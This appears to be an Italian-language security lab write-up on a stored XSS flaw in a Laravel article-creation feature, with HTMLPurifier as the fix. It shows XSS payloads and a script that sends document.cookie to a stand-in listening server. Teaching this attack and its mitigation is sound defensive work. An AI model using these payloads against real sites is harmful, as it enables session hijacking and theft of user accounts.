# CHALLENGE 5: Validazione contenuto articolo non presente o non corretta

Durante la creazione di un articolo si può manomettere il body della richiesta con un
tool tipo BurpSuite in modalità proxy in modo da evitare l'auto escape eseguito
dall'editor stesso e far arrivare alla funzionalità di creazione articolo uno script
malevolo nel testo.

![Attacco XSS](../images/requestPOST_capture.png)

![Attacco XSS](../images/requestPOST_capture2.png)

Esempi di payload malevoli:
```html
<script>alert('hacked')</script>
```

```html
<img src="x" onerror="alert('hacked')">
```
Una volta che si mostra l’alert abbiamo la conferma che l’hack ha funzionato quindi
possiamo procedere con un payload più complesso che per esempio rubi i cookies e
li invii ad un server in ascolto (da creare nel caso).

![Attacco XSS](../images/attaccoXSS1_riuscito.png)

Esempio di payload più complesso che rubi i cookies e li invii ad un server in ascolto:
```html
<script>
    fetch('http://ilnostroip/xss_server.php?cookie=' + document.cookie)
</script>
```

![Server XSS](../images/ServerXSS.png)

![Server XSS](../images/XSS_logresult.png)

Ecco come possono essere rubati dei cookies preziosi.

## Mitigazione

Useremo **HTMLPurifier** che è il modo più sicuro e affidabile per mitigare Stored XSS senza dover reinventare la sanitizzazione manuale.

Lo installeremo via *Composer*:

```
composer require ezyang/htmlpurifier
```

E nell'`ArticleController`:

```php
use HTMLPurifier;
use HTMLPurifier_Config;

public function store(Request $request)
{
    $request->validate([
        'title' => 'required|unique:articles|min:5',
        'subtitle' => 'required|min:5',
        'body' => 'required|min:10',
        'image' => 'required|image',
        'category' => 'required',
        'tags' => 'required'
    ]);

    $config = HTMLPurifier_Config::createDefault();
    $config->set('HTML.Allowed', 'p,b,a[href],i,u,ul,li,ol,br'); // whitelist dei tag
    $purifier = new HTMLPurifier($config);

    $cleanBody = $purifier->purify($request->body);

    $article = Article::create([
        'title' => $request->title,
        'subtitle' => $request->subtitle,
        'body' => $cleanBody,
        'image' => $request->file('image')->store('public/images'),
        'category_id' => $request->category,
        'user_id' => Auth::user()->id,
        'slug' => Str::slug($request->title),
    ]);

    // ... (gestione tag e logging come già presente)
}
```

### Risultato:

![XSS Risultato DB](../images/XSS_DBresult.png)

Avendo inserito solo il tag `<script></script>` all'interno del campo `body` tramite Burp, *HTMLPurifier* lo rimuove automaticamente prima che il contenuto venga salvato nel database. In questo modo, anche la visualizzazione dell’articolo risulta sicura, poiché eventuali elementi pericolosi (come gli script) vengono filtrati prima del salvataggio.

(Nel nostro caso avendo inserito nient'altro che un tag `<script></script>`, l’articolo apparirà con il body vuoto, proprio perché il contenuto è stato considerato dannoso e rimosso.) 